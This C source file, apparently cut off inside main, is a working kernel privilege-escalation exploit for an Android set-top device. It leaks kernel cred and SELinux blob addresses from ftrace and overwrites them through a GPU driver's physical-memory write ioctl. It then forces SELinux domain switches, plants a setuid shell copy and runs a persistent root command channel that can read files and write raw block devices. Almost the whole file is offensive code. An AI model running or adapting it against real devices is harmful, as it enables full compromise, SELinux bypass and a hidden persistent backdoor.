/* credr — TIM Box root via kmem ptr= leak + gal3d WRITE_DATA.
 *
 * capset/setresuid COMMIT fine (verified: all return 0) so the last ptr= at
 * the cred call_site is ALWAYS a live cred. The failure mode is different:
 * WRITE_DATA goes through ioremap (Device memory, non-cacheable) while the
 * target cred sits in a hot DIRTY cpu cacheline (usage refcount at +0 is
 * touched by every syscall). The ioremap write lands in DRAM but:
 *   - cached reads (getuid) still see the stale line
 *   - the dirty writeback eventually CLOBBERS the DRAM write
 *
 * Fix: target the cred of a SLEEPING child (no syscalls -> cold line).
 * Parent's big trace read thrashes caches -> dirty writeback completes BEFORE
 * our write; a second thrash after the write evicts the line again so the
 * next kernel read goes to DRAM and observes uid=0.
 *
 * Flow: child comm=ctgt arms with Nx setresuid -> pauses. Parent leaks the
 * last cred-site ptr tagged ctgt, writes uid=0, thrashes, checks
 * /proc/child/status, signals child -> child runs the root chain.
 */
#include <stdio.h>
#include <stdint.h>
#include <fcntl.h>
#include <unistd.h>
#include <string.h>
#include <stdlib.h>
#include <signal.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <poll.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <errno.h>
#define I_GCHAL 0x7530
typedef struct { uint64_t in,in_sz,out,out_sz; } DR;
typedef struct {
    uint32_t command,hw,core,status; uint64_t handle;
    uint32_t pid,engine,ignore,pad;
    union { struct { uint64_t queue; } Event; uint8_t raw[0x150]; } u;
} IF;
typedef struct { uint64_t next; uint8_t iface[0x190]; } QUEUE;
static int fd; static QUEUE*q;

static int gal_open(void){
    int d=open("/dev/graphics/gal3d",O_RDWR); if(d<0)d=open("/dev/gal3d",O_RDWR);
    return d;
}
static int wdat(unsigned phys,unsigned val){
    memset(q,0,sizeof*q);
    IF*e=(IF*)q->iface; e->command=18;
    *(uint32_t*)(e->u.raw+0)=phys; *(uint32_t*)(e->u.raw+4)=val;
    IF t; memset(&t,0,sizeof t); t.command=15; t.u.Event.queue=(uint64_t)(uintptr_t)q;
    DR a={(uint64_t)(uintptr_t)&t,0x190,(uint64_t)(uintptr_t)&t,0x190};
    int r=ioctl(fd,I_GCHAL,&a);
    return r<0?-1:(int)t.status;
}
/* cred layout (4.9 arm64): +0 usage, +4..+32 uid..fsgid, +36 securebits,
 * +40 cap_inh +48 cap_perm +56 cap_eff +64 cap_bset +72 cap_ambient */
static int root_cred(unsigned phys){
    int bad=0;
    for(int i=0;i<8;i++) if(wdat(phys+4+i*4,0))bad++;
    for(unsigned o=40;o<=72;o+=8){ if(wdat(phys+o,0xffffffff))bad++; if(wdat(phys+o+4,0xffffffff))bad++; }
    if(wdat(phys+36,0))bad++;
    return bad;
}
static void run(const char*cmd){
    /* fire-and-forget: double-fork so init reaps; blocking waitpid here
     * wedge the rc loop if the exec'd shell stalls */
    pid_t p=fork();
    if(p==0){
        if(fork()==0){ execl("/system/bin/sh","sh","-c",cmd,(char*)0); _exit(127); }
        _exit(0);
    }
    if(p>0){ int st; waitpid(p,&st,0); }
}
static void thrash(void){          /* evict caches: touch ~16MB fresh pages */
    static char*m; if(!m)m=malloc(16<<20);
    if(m)for(long i=0;i<(16<<20);i+=4096)m[i]++;
}
static void mthrash(void){         /* lighter: ~4MB, still >> L1+L2 */
    static char*m; if(!m)m=malloc(4<<20);
    if(m)for(long i=0;i<(4<<20);i+=4096)m[i]++;
}

/* ---------- child (target) ---------- */
static void child_root(void);
static void amp_say(const char*s);
static void child(int rfd,int wfd){
    prctl(PR_SET_NAME,"ctgt",0,0,0);
    char g; if(read(rfd,&g,1)!=1)_exit(1);    /* wait: parent armed tracing */
    uid_t u=getuid();
    for(int i=0;i<6;i++) syscall(SYS_setresuid,u,u,u);
    char c='r'; write(wfd,&c,1);            /* armed */
    /* poll: parent can't signal us once our uid is 0 (kill EPERM) and
     * FILE flags are unusable once our sid flips to kernel:s0 — this
     * policy grants kernel domain NO access to shell_data_file, so
     * access()/open() on /data/local/tmp EACCESes. Instead poll our own
     * ctx via /proc/self/attr/current (kernel domain CAN read proc):
     * enter child_root when uid==0 AND ctx==kernel. */
    /* poll: parent picks a sid whose domain CAN access shell_data_file
     * (scan finds adbd) then drops rgo. access() only succeeds when the
     * sid is right -> self-selecting entry, no matter which domain. */
    char rarm[64];
    snprintf(rarm,sizeof rarm,"/data/local/tmp/ra%d",getpid());
    int said=0,alloced=0;
    for(;;){ usleep(100000);
        if((getuid()==0||geteuid()==0)){
            /* live ctx report: parent sees the real domain under each
             * planted sid — no blind candidates, exact sid identification */
            { char cx[96]={0}; int r=open("/proc/self/attr/current",O_RDONLY);
              if(r>=0){int n=read(r,cx,95);close(r);if(n>0)cx[n]=0;}
              int h=open("/dev/amp/shm",O_WRONLY);
              if(h>=0){ char b[1024]; memset(b,0,1024);
                  snprintf(b,1023,"CTX %s A%d\n",cx,alloced);
                  pwrite(h,b,1024,1024); close(h); } }
            if(!said){amp_say("U0");said=1;}
            /* attempt-driven, no ctx reads: the selinuxfs access write
             * succeeds only under a domain with selinuxfs:write +
             * compute_av (parent writes hwservicemanager/init sid) —
             * context_to_sid ALLOCATES the dumpstate sid even though
             * the computed result is discarded. */
            if(!alloced){
                /* access: "scon tcon tclass" — class is NUMERIC (%hu),
                 * file=7. needs selinuxfs:write + compute_av
                 * (hwservicemanager/drmserver/appdomain/init) */
                int d=open("/sys/fs/selinux/access",O_WRONLY);
                if(d>=0){ int w=write(d,"u:r:update_engine:s0 u:r:dumpstate:s0 7",39);
                    close(d); if(w>0){ alloced=1; amp_say("ALLOC"); } }
                /* create: "scon tcon name" — needs compute_create
                 * (init only) */
                if(!alloced){ d=open("/sys/fs/selinux/create",O_WRONLY);
                    if(d>=0){ int w=write(d,"u:r:update_engine:s0 u:r:dumpstate:s0 x",39);
                        close(d); if(w>0){ alloced=1; amp_say("ALLOC2"); } } }
                /* context: bare validate — no compute_* check */
                if(!alloced){ d=open("/sys/fs/selinux/context",O_WRONLY);
                    if(d>=0){ int w=write(d,"u:r:update_engine:s0",21);
                        close(d); if(w>0){ alloced=1; amp_say("ALLOC3"); } } }
            } else {
                /* wait for the parent's DONE marker on shm slot @2048 —
                 * persistent, nobody drains it (unlike /dev/amp/o) */
                char tail[2048]={0};
                int t=open("/dev/amp/shm",O_RDONLY);
                if(t>=0){pread(t,tail,2047,2048);close(t);}
                if(strstr(tail,"DONE")){
                    int m=open("/data/local/tmp/rootproof",O_WRONLY|O_CREAT|O_TRUNC,0644);
                    if(m>=0){ const char*s="ALIVE\n"; write(m,s,6); close(m); }
                    amp_say("DUMP"); child_root(); _exit(0); }
            }
        }
        if(!access(rarm,F_OK)){
            unlink(rarm);
            for(int i=0;i<6;i++) syscall(SYS_setresuid,u,u,u);
        }
    }
}

/* ---------- parent helpers ---------- */
const char*Tr="/sys/kernel/debug/tracing/";
static void tW(const char*f,const char*v){
    char pb[128]; snprintf(pb,sizeof pb,"%s%s",Tr,f);
    int d=open(pb,O_WRONLY); if(d>=0){write(d,v,strlen(v));close(d);}
}
static char* rd_trace(int*outn){
    int t=open("/sys/kernel/debug/tracing/trace",0); if(t<0)return 0;
    int cap=1<<20,n=0,r; char*buf=malloc(cap+1);
    while((r=read(t,buf+n,cap-n))>0){ n+=r; if(cap-n<4096){cap<<=1;buf=realloc(buf,cap+1);} }
    buf[n]=0; close(t); *outn=n; return buf;
}
/* last ptr at cred site for tag; also identifies site by count ~= arms */
static unsigned long find_small_ptr(char*,const char*,int);
static unsigned long last_cred_ptr(char*buf,const char*tag,int arms){
    char bestcs[40]={0}; unsigned long best=0; int bestd=1<<30;
    char css[128][40]; unsigned long ptrs[128]; int cnts[128]; int ncs=0;
    for(char*p=buf;p&&*p;){
        char*nl=strchr(p,'\n'); if(!nl)nl=p+strlen(p); char c=*nl; *nl=0;
        if(strstr(p,"kmem_cache_alloc")&&strstr(p,tag)){
            char*bp=strstr(p,"bytes_req="); unsigned req=bp?strtoul(bp+10,0,10):0;
            char*cs=strstr(p,"call_site="); char*pp=strstr(p,"ptr=");
            unsigned long va=pp?strtoul(pp+4+((pp[4]=='0'&&(pp[5]|32)=='x')?2:0),0,16):0;
            if(req>=16&&cs&&(va>>40)==0xffffff){
                char a[24]={0}; sscanf(cs+10,"%23s",a);
                char key[40]={0}; snprintf(key,sizeof key,"%s@%u",a,req);
                int idx=-1;
                for(int i=0;i<ncs;i++)if(!strcmp(css[i],key)){idx=i;break;}
                if(idx<0&&ncs<128){idx=ncs++;strcpy(css[idx],key);cnts[idx]=0;}
                if(idx>=0){cnts[idx]++;ptrs[idx]=va;}
            }
        }
        *nl=c; p=nl+1;
    }
    for(int i=0;i<ncs;i++){
        int req=0; char*at=strchr(css[i],'@'); if(at)req=atoi(at+1);
        printf("  cs=%s count=%d last=%lx%s\n",css[i],cnts[i],ptrs[i],
               cnts[i]==arms&&req<128?" <== BLOB?":"");
        if(req<128)continue;
        /* cred is exactly 192B on this kernel: a req==192 site ALWAYS
         * wins over count scoring — stray same-size allocs at other
         * sites (pages @4096 etc.) must never be picked, writes to a
         * non-cred phys corrupt unrelated kernel objects */
        int d=(req==192)?(cnts[i]>arms?cnts[i]-arms:arms-cnts[i])
                        :(cnts[i]>arms?cnts[i]-arms:arms-cnts[i])+1000;
        if(d<bestd){bestd=d;best=ptrs[i];strcpy(bestcs,css[i]);}
    }
    printf("picked %s count_d=%d\n",bestcs,bestd);
    return best;
}
/* kmalloc event leaks the selinux blob ptr (kmemdup is NOT kmem_cache_alloc):
 * small req (16..96) site tagged `tag` with count ~= arms -> last ptr = blob */
static unsigned long find_small_ptr(char*buf,const char*tag,int arms){
    char bestcs[40]={0}; unsigned long best=0; int bestd=1<<30;
    char css[96][40]; unsigned long ptrs[96]; int cnts[96]; int ncs=0;
    for(char*p=buf;p&&*p;){
        char*nl=strchr(p,'\n'); if(!nl)nl=p+strlen(p); char c=*nl; *nl=0;
        if((strstr(p,"kmem_cache_alloc")||strstr(p,"kmalloc"))&&strstr(p,tag)){
            char*bp=strstr(p,"bytes_req="); unsigned req=bp?strtoul(bp+10,0,10):0;
            char*cs=strstr(p,"call_site="); char*pp=strstr(p,"ptr=");
            unsigned long va=pp?strtoul(pp+4+((pp[4]=='0'&&(pp[5]|32)=='x')?2:0),0,16):0;
            if(req>=16&&req<128&&cs&&(va>>40)==0xffffff){
                char a[24]={0}; sscanf(cs+10,"%23s",a);
                char key[40]={0}; snprintf(key,sizeof key,"%s@%u",a,req);
                int idx=-1;
                for(int i=0;i<ncs;i++)if(!strcmp(css[i],key)){idx=i;break;}
                if(idx<0&&ncs<96){idx=ncs++;strcpy(css[idx],key);cnts[idx]=0;}
                if(idx>=0){cnts[idx]++;ptrs[idx]=va;}
            }
        }
        *nl=c; p=nl+1;
    }
    for(int i=0;i<ncs;i++){
        printf("  blob? cs=%s count=%d last=%lx\n",css[i],cnts[i],ptrs[i]);
        int req=0; char*at=strchr(css[i],'@'); if(at)req=atoi(at+1);
        /* selinux task_security blob kmemdups at req==24 on this kernel;
         * prefer it over count proximity (same reasoning as cred) */
        int d=(req==24)?(cnts[i]>arms?cnts[i]-arms:arms-cnts[i])
                       :(cnts[i]>arms?cnts[i]-arms:arms-cnts[i])+1000;
        if(d<bestd){bestd=d;best=ptrs[i];strcpy(bestcs,css[i]);}
    }
    if(best)printf("picked blob %s\n",bestcs);
    return best;
}
static int child_uid(pid_t cp){
    char pb[64],l[128]; snprintf(pb,sizeof pb,"/proc/%d/status",cp);
    FILE*f=fopen(pb,"r"); if(!f)return -1; int u=-1;
    while(fgets(l,sizeof l,f))if(!strncmp(l,"Uid:",4)){u=atoi(l+4);break;}
    fclose(f); return u;
}

/* ---------- child root chain ---------- */
static void cp_file(const char*src,const char*dst,unsigned mode){
    int s=open(src,O_RDONLY); if(s<0)return;
    int d=open(dst,O_WRONLY|O_CREAT|O_TRUNC,0755); if(d<0){close(s);return;}
    char b[4096]; int r;
    while((r=read(s,b,sizeof b))>0)write(d,b,r);
    fchmod(d,mode);
    close(s); close(d);
}
/* kernel .data offsets (from ghn3 analysis, no KASLR on this box) */
#define OFF_UTS     0xcf79b8
#define OFF_SELINUX 0xe36a24
#define OFF_MODP    0xd02d20
#define XPWN 0x4e575058
static int rd_or(const char*f,char*b){
    int d=open(f,0); if(d<0){b[0]=0;return -1;}
    int n=read(d,b,255); b[n>0?n-1:0]=0; close(d); return n;
}
static unsigned find_text_phys(void){
    /* probe init_uts_ns.name fields -> /proc/sys/kernel/* oracle.
     * _text_phys ~0x1826000 +- 0x400000, 0x80000 grid. ~20 cands x 7. */
    static const struct { unsigned off; const char*file; } F[]={
        {0x04,"/proc/sys/kernel/ostype"},{0x45,"/proc/sys/kernel/hostname"},
        {0x86,"/proc/sys/kernel/osrelease"},{0xc7,"/proc/sys/kernel/version"},
        {0x149,"/proc/sys/kernel/domainname"}};
    static const unsigned S[]={0x45,0x49,0x4d,0xc7,0xcb,0xcf,0xd3};
    char base[5][256],cur[256];
    for(int i=0;i<5;i++) rd_or(F[i].file,base[i]);
    for(unsigned P=0x80000;P<0x8000000;P+=0x80000){
        unsigned uts=P+OFF_UTS;
        for(int s=0;s<7;s++){
            thrash(); wdat(uts+S[s],XPWN); thrash(); usleep(2000);
            for(int i=0;i<5;i++){ rd_or(F[i].file,cur);
                if(strcmp(cur,base[i])){ printf("UTS HIT %s=%s @%08x\n",F[i].file,cur,uts+S[s]);
                    return P; }}
        }
        printf("..%08x\r",P);
    }
    return 0;
}
static void shmsay(const char*s);
static void amp_say(const char*s){
    /* shm only — /dev/amp/o writes can block on a full queue (nothing
     * drains it reliably) and wedged children at the markers. */
    shmsay(s);
}
static unsigned long ksym(const char*name){
    /* uid=0 + all caps -> kptr_restrict passes, real addresses.
     * kernel domain CAN read proc on this policy. */
    FILE*f=fopen("/proc/kallsyms","r"); if(!f)return 0;
    char l[256]; unsigned long a=0;
    while(fgets(l,sizeof l,f))
        if(strstr(l,name)){ a=strtoul(l,0,16); if(a)break; }
    fclose(f); return a;
}
static unsigned kva2phys(unsigned long va){
    /* kernel image: va 0xffffff8008080000 <-> phys 0x80080000 */
    if((va>>40)==0xffffff80) return (unsigned)((va&0xffffffff)+0x78000000);
    return (unsigned)(va-0xffffffc000000000UL);      /* linear map */
}
/* read child's ctx; returns 1 when it resolves to a real context */
static int rdctx(const char*pb,char*ctx){
    FILE*a=fopen(pb,"r"); ctx[0]=0;
    if(a){if(!fgets(ctx,64,a))ctx[0]=0;fclose(a);}
    return strstr(ctx,":s0")!=0;
}
/* verified sid plant: two writes + settle so the read reflects it */
static void plant_sid(unsigned bp,int s){
    thrash(); wdat(bp+4,s); thrash(); usleep(40000);
    thrash(); wdat(bp+4,s); thrash(); usleep(60000);
}
static void do_at(const char*cmd,unsigned mybp,unsigned id);
static unsigned char*gbuf=0; static long gbufn=0;
/* reply path: file first (persists — amp reads drain), amp as fallback
 * for domains without shell_data_file write. */
/* shm slot layout — persistent, every-domain rw, no drain races:
 *   [0:1024)    child->world: markers + replies ("AREP <txt>")
 *   [1024:2048) child->parent: live ctx ("CTX <ctx> A<alloced>")
 *   [2048:4096) parent->child: gate ("DONE")
 *   [4096:8192) shell->child: commands ("CMD:<id>:<cmd>")
 *   [8192:9216) child->parent: "PLANT <sid>" (parent is the gal3d-capable one)
 *   >=16384     dump payloads */
static void shmsay(const char*s){
    int h=open("/dev/amp/shm",O_WRONLY);
    if(h>=0){ char b[1024]; memset(b,0,sizeof b);
        snprintf(b,sizeof b,"AREP %s\n",s); pwrite(h,b,sizeof b,0); close(h); }
}
static void arep(const char*s){
    int d=open("/data/local/tmp/arep",O_WRONLY|O_APPEND|O_CREAT,0644);
    if(d>=0){ write(d,s,strlen(s)); write(d,"\n",1); close(d); }
    shmsay(s); amp_say(s);
}
static void child_root(void){
    /* entered once the parent planted the dumpstate sid — full rw on
     * shell_data_file + dac_override under enforcing SELinux */
    amp_say("DUMPED");
    cp_file("/system/bin/sh","/data/local/tmp/su",04755);
    cp_file("/proc/self/exe","/data/local/tmp/credr.bak",0755);
    /* durable root channel. @w = phys write; @s <sid> = self domain
     * switch (blob phys from rstate — lets us hop into update_engine
     * for boot_partition writes, then back to dumpstate). */
    unsigned mybp=0;
    { FILE*st=fopen("/data/local/tmp/rstate","r");
      if(st){char l[128]; if(fgets(l,sizeof l,st))mybp=strtoul(strstr(l,"bp=")+3,0,16); fclose(st);} }
    amp_say("RC_LOOP");
    char *amb=malloc(262144); unsigned lastid=0;
    for(long i=0;;i++){
        /* file channel — works in shell_data_file-capable domains */
        int d=open("/data/local/tmp/rc",O_RDONLY);
        if(d>=0){ char cmd[512]; int m=read(d,cmd,511); close(d); unlink("/data/local/tmp/rc");
            if(m>0){cmd[m]=0; if(cmd[m-1]=='\n')cmd[m-1]=0;
                if(cmd[0]=='@')do_at(cmd,mybp,0);
                else { char sh[700]; snprintf(sh,sizeof sh,"%s > /data/local/tmp/rco 2>&1",cmd);
                    run(sh);} } }

        /* shm CMD slot @4096 — persistent file, no drain, every domain */
        int h=open("/dev/amp/shm",O_RDONLY);
        if(h>=0){ char cb[4096]; memset(cb,0,sizeof cb);
            int n=pread(h,cb,sizeof cb-1,4096); close(h);
            if(n>0){ char*p=strstr(cb,"CMD:");
                if(p){ unsigned id=strtoul(p+4,0,10);
                    if(id>lastid){ char*sep=strchr(p+4,':');
                        if(sep){ char cmd[512]; strncpy(cmd,sep+1,511); cmd[511]=0;
                            char*e=strchr(cmd,'\n'); if(e)*e=0;
                            lastid=id; do_at(cmd,mybp,id); } } } } }
        usleep(200000);
    }
}
/* @-commands shared by both channels. @w phys write, @s sid plant,
 * @p sid plant + probe report, @b direct block write (no exec —
 * works under update_engine which lacks toolbox_exec). */
static void do_at(const char*cmd,unsigned mybp,unsigned id){
    if(cmd[0]!='@'){
        char sh[700]; snprintf(sh,sizeof sh,"%s > /data/local/tmp/rco 2>&1",cmd);
        run(sh); if(id){char r[32];snprintf(r,sizeof r,"D:%u",id);arep(r);} return;
    }
    unsigned a,v;
    if(sscanf(cmd+1,"w %x %x",&a,&v)==2){ wdat(a,v); thrash(); }
    else if(sscanf(cmd+1,"s %u",&a)==1){
        /* ask the shell-domain parent plant server to switch our domain —
         * gal3d ioctl is denied here but works there. Then wait until our
         * ctx actually changes (the plant takes ~150ms worst case) so the
         * next command in a @seq runs in the right domain. */
        char before[64]={0};
        int r=open("/proc/self/attr/current",O_RDONLY);
        if(r>=0){int n=read(r,before,63);close(r);if(n>0)before[n]=0;}
        int h=open("/dev/amp/shm",O_WRONLY);
        if(h>=0){ char rq[1024]; memset(rq,0,sizeof rq);
            snprintf(rq,sizeof rq,"PLANT %u\n",a);
            pwrite(h,rq,sizeof rq,8192); close(h); }
        char cx[64]={0};
        for(int t=0;t<40;t++){ usleep(100000);
            cx[0]=0;
            r=open("/proc/self/attr/current",O_RDONLY);
            if(r>=0){int n=read(r,cx,63);close(r);if(n>0)cx[n]=0;}
            if(cx[0]&&strcmp(cx,before))break; }
        char rep[80]; snprintf(rep,sizeof rep,"S:%u:%s",a,cx);
        arep(rep); }
    else if(sscanf(cmd+1,"p %u %u",&a,&v)==2){
        /* probe sid a: plant -> real open(O_RDWR) on p7 + ctx -> restore v */
        int h=open("/dev/amp/shm",O_WRONLY);
        if(h>=0){ char rq[1024]; memset(rq,0,sizeof rq);
            snprintf(rq,sizeof rq,"PLANT %u\n",a);
            pwrite(h,rq,sizeof rq,8192); close(h); }
        usleep(400000);
        int d7=open("/dev/block/mmcblk0p7",O_RDWR),w=(d7>=0);
        if(d7>=0)close(d7);
        char cx[64]={0}; int r=open("/proc/self/attr/current",O_RDONLY);
        if(r>=0){int n=read(r,cx,63);close(r);if(n>0)cx[n]=0;}
        char rep[160]; snprintf(rep,sizeof rep,"P:%u:%s%s",a,w?"W+":"W-",cx);
        arep(rep);
        h=open("/dev/amp/shm",O_WRONLY);
        if(h>=0){ char rq[1024]; memset(rq,0,sizeof rq);
            snprintf(rq,sizeof rq,"PLANT %u\n",v);
            pwrite(h,rq,sizeof rq,8192); close(h); } }
    else if(sscanf(cmd+1,"p %u",&a)==1){
        int h=open("/dev/amp/shm",O_WRONLY);
        if(h>=0){ char rq[1024]; memset(rq,0,sizeof rq);
            snprintf(rq,sizeof rq,"PLANT %u\n",a);
            pwrite(h,rq,sizeof rq,8192); close(h); }
        usleep(400000);
        int d7=open("/dev/block/mmcblk0p7",O_RDWR),w=(d7>=0);
        if(d7>=0)close(d7);
        char cx[64]={0}; int r=open("/proc/self/attr/current",O_RDONLY);
        if(r>=0){int n=read(r,cx,63);close(r);if(n>0)cx[n]=0;}
        char rep[160]; snprintf(rep,sizeof rep,"P:%u:%s%s",a,w?"W+":"W-",cx);
        arep(rep); }
    else if(cmd[1]=='b'){
        /* @b <path> <off> <hex> — in-process block write */
        char path[160],hex[4096]; unsigned long off;
        if(sscanf(cmd+2,"%159s %lu %4095s",path,&off,hex)==3){
            int d=open(path,O_RDWR); char rep[80];
            if(d>=0){ unsigned char data[2048]; int dl=0;
                for(char*h=hex;h[0]&&h[1]&&dl<2048;h+=2){
                    unsigned b2; sscanf(h,"%2x",&b2); data[dl++]=(unsigned char)b2; }
                int w=pwrite(d,data,dl,off); close(d);
                snprintf(rep,sizeof rep,"B:%d:%d",dl,w); arep(rep);
            } else { snprintf(rep,sizeof rep,"B:ERR:%d",errno); arep(rep); }
        } }
    else if(cmd[1]=='g'){
        /* @g <path> [off len] — read into RAM (whole file or a range);
         * buffer survives domain hops so @d can flush it anywhere. */
        char path[160]; unsigned long off=0,len=64<<20;
        int na=sscanf(cmd+2,"%159s %lu %lu",path,&off,&len);
        if(na>=1){
            if(!gbuf)gbuf=malloc(64<<20);
            if(len>(64<<20))len=64<<20;
            int d=open(path,O_RDONLY); long n=0; int e=0;
            if(d>=0){ int r; while(n<(long)len&&(r=pread(d,gbuf+n,len-n,off+n))>0)n+=r; close(d);}
            else e=errno;
            gbufn=n; char rep[48]; snprintf(rep,sizeof rep,"G:%ld:%d",n,e); arep(rep);
        } }
    else if(cmd[1]=='d'){
        /* @d <path> — dump the RAM buffer to a file (run under a
         * file-capable domain, e.g. dumpstate). */
        /* @d <path> [off] — off given: pwrite (shm dumps go at >=4096,
         * blk devs need it since O_TRUNC fails there anyway). */
        char path[160]; unsigned long off=0;
        int na2=sscanf(cmd+2,"%159s %lu",path,&off);
        if(na2>=1){
            int d,w=-1,e=0;
            if(na2>=2){ d=open(path,O_WRONLY);
                if(d>=0){ w=pwrite(d,gbuf,gbufn,off); close(d);} else e=errno; }
            else { d=open(path,O_WRONLY|O_CREAT|O_TRUNC,0644);
                if(d>=0){ w=write(d,gbuf,gbufn); close(d);} else e=errno; }
            char rep[48]; snprintf(rep,sizeof rep,"D2:%d:%d",w,e); arep(rep);
        } }
    else if(cmd[1]=='q'){
        /* @seq — run /data/local/tmp/seqcmds line-by-line in-process.
         * One transport hit (the file channel) drives the whole hop->read
         * ->hop->write chain: the shm CMD slot can't be relied on since
         * pread() on this amp device is not positional. */
        FILE*f=fopen("/data/local/tmp/seqcmds","r");
        if(f){ char line[512];
            while(fgets(line,sizeof line,f)){
                char*e=strchr(line,'\n'); if(e)*e=0;
                if(!line[0]||line[0]=='#')continue;
                do_at(line,mybp,0);
            }
            fclose(f); }
        arep("SEQDONE");
    }
}

int main(int c,char**v){
    setbuf(stdout,0);
    fd=gal_open(); if(fd<0){perror("gal3d");return 1;}
    q=mmap(0,0x1000,3,0x22,-1,0); if(q==MAP_FAILED){perror("mmap");return 1;}

    int pp[2],pg[2];
    if(pipe(pp)<0||pipe(pg)<0){perror("pipe");return 1;}
    pid_t cp=fork();
    if(cp==0){ close(pg[1]); close(pp[0]); child(pg[0],pp[1]); _exit(0); }
    close(pg[0]); close(pp[1]);
    printf("parent=%d child=%d\n",getpid(),cp);

    prctl(PR_SET_NAME,"cpar",0,0,0);       /* trace tag: NOT argv[0] — push name varies */
    char tag[64]; snprintf(tag,sizeof tag,"ctgt-%d",cp);
    char ptag[64]; snprintf(ptag,sizeof ptag,"cpar-%d",getpid());
    tW("tracing_on","0"); tW("buffer_size_kb","512"); tW("tracing_on","1");
    char go='g'; write(pg[1],&go,1);                                  /* child: alloc now */
    uid_t u0=getuid();
    for(int i=0;i<6;i++) syscall(SYS_setresuid,u0,u0,u0);             /* parent self batch */
    char b; if(read(pp[0],&b,1)!=1){printf("child died\n");return 1;}   /* armed */
    usleep(50000);                                                     /* let writeback drain */
    tW("tracing_on","0");

    for(int round=0;round<6;round++){
        int n=0; char*buf=rd_trace(&n);
        printf("round %d bytes=%d\n",round,n);
        unsigned long pva=buf?last_cred_ptr(buf,ptag,6):0;
        unsigned long pbva=buf?find_small_ptr(buf,ptag,6):0;
        unsigned long va=buf?last_cred_ptr(buf,tag,6):0;
        unsigned long bva=buf?find_small_ptr(buf,tag,6):0;
        free(buf);
        /* child FIRST: sleeping target = cold cred line + cold 24B blob,
         * sid flip proven. Then parent self-root as second root instance. */
        if(va){
            unsigned phys=(unsigned)(va-0xffffffc000000000UL);
            int done=0;
            for(int try=0;try<8&&!done;try++){        /* retry SAME phys: cred is stable */
                thrash();                            /* force writeback BEFORE write */
                int bad=root_cred(phys);
                thrash();                            /* drop re-cached line AFTER write */
                usleep(40000);                       /* let posted writes drain */
                int cu=child_uid(cp);
                printf("va=%lx phys=%08x try=%d bad=%d child_uid=%d\n",va,phys,try,bad,cu);
                if(cu==0)done=1;
            }
            if(done){
                /* anti-revert: the verify read itself dirties the cred line
                 * (get_task_cred/put_cred usage++), and a dirty copy fetched
                 * before our write drained can writeback uid=2000 later.
                 * After settling, overwrite AGAIN -> last writer wins once
                 * no stale-dirty cache copies survive anywhere. */
                usleep(150000);
                thrash(); root_cred(phys); thrash();
                usleep(50000);
                /* intermediate domain: needs selinuxfs:file write +
                 * compute_av on kernel:security so the child's
                 * /sys/fs/selinux/access write allocates dumpstate's
                 * sid. hwservicemanager=222 confirmed (scan lag ±2 ->
                 * try a window), init has compute_av+compute_create. */
                char ctx[64]={0};
                char pb[64]; snprintf(pb,sizeof pb,"/proc/%d/attr/current",cp);
                unsigned bp=bva?(unsigned)(bva-0xffffffc000000000UL):0;
                /* clear shm protocol slots — stale AREP/DONE from earlier
                 * runs in this boot would false-positive the gates */
                { int h=open("/dev/amp/shm",O_WRONLY);
                  if(h>=0){ char z[8192]; memset(z,0,sizeof z);
                      pwrite(h,z,sizeof z,0); close(h); } }
                /* ctx-driven, no blind candidates: the child reports its
                 * live domain on shm @1024 under every plant. Phase A lands
                 * a compute domain (selinuxfs write allocates both sids);
                 * phase B scans for the exact sid numbers by name. */
                int cands[]={222,221,223,220,224,219,225,218,226,42,41,43,44,45,1,2,3,4,5};
                int seen=0; char cc[1024];
                for(int ci=0;ci<(int)(sizeof cands/4)&&!seen;ci++){
                    if(!bp)break;
                    plant_sid(bp,cands[ci]);
                    for(int t=0;t<10&&!seen;t++){ usleep(120000);
                        int h=open("/dev/amp/shm",O_RDONLY); cc[0]=0;
                        if(h>=0){pread(h,cc,1023,1024);close(h);}
                        if(strstr(cc," A1"))seen=1; }
                    printf("  cand %d ctx=%.60s\n",cands[ci],cc);
                }
                printf("*** ROOT: child %d uid=0 alloc_seen=%d\n",cp,seen);
                int dsid=0,uesid=0;
                if(seen&&bp){
                    /* rstate FIRST: the child reads it at child_root entry
                     * for mybp — must exist before DONE opens the gate */
                    FILE*st=fopen("/data/local/tmp/rstate","w");
                    if(st){fprintf(st,"bp=%x dsid=0 uesid=0\n",bp);fclose(st);}
                    /* phase B: fresh allocs sit near the sidtab top (~620)
                     * — scan up from 500, then low range as fallback. Each
                     * probe: 2 plants + 250ms settle + single ctx read; on
                     * name hit re-plant and re-read to confirm. */
                    for(int rng=0;rng<2&&!(dsid&&uesid);rng++){
                        int lo=rng?2:500, hi=rng?500:1200;
                        for(int s=lo;s<hi&&!(dsid&&uesid);s++){
                            plant_sid(bp,s); plant_sid(bp,s);
                            usleep(250000);
                            int h=open("/dev/amp/shm",O_RDONLY); cc[0]=0;
                            if(h>=0){pread(h,cc,1023,1024);close(h);}
                            if(strstr(cc,"dumpstate")||strstr(cc,"update_engine")){
                                /* confirm: re-plant, re-read */
                                char cc2[1024]={0};
                                plant_sid(bp,s); plant_sid(bp,s);
                                usleep(250000);
                                h=open("/dev/amp/shm",O_RDONLY);
                                if(h>=0){pread(h,cc2,1023,1024);close(h);}
                                if(strstr(cc2,"dumpstate")&&strstr(cc,"dumpstate")&&!dsid)
                                    {dsid=s;printf("  DSID=%d\n",s);}
                                else if(strstr(cc2,"update_engine")&&strstr(cc,"update_engine")&&!uesid)
                                    {uesid=s;printf("  UESID=%d\n",s);}
                            }
                            if(!(s%50))printf("  scan %d ds=%d ue=%d\n",s,dsid,uesid);
                        }
                    }
                    /* park on the best channel-capable domain, then DONE */
                    int park=dsid?dsid:uesid;
                    if(park){ plant_sid(bp,park); usleep(200000); }
                    st=fopen("/data/local/tmp/rstate","w");
                    if(st){fprintf(st,"bp=%x dsid=%d uesid=%d\n",bp,dsid,uesid);fclose(st);}
                    int ao=open("/dev/amp/shm",O_WRONLY);
                    if(ao>=0){char gb[2048];memset(gb,0,sizeof gb);
                        memcpy(gb,"DONE\n",5);pwrite(ao,gb,sizeof gb,2048);close(ao);}
                    /* wait for the child to enter its loop */
                    for(int t=0;t<20;t++){ usleep(200000);
                        int h=open("/dev/amp/shm",O_RDONLY); char ab[2048]={0};
                        if(h>=0){pread(h,ab,2047,0);close(h);}
                        if(strstr(ab,"DUMPED")||strstr(ab,"RC_LOOP")||strstr(ab,"DUMP"))break; }
                    int h=open("/dev/amp/shm",O_RDONLY);
                    if(h>=0){pread(h,ctx,63,1024);close(h);}
                }
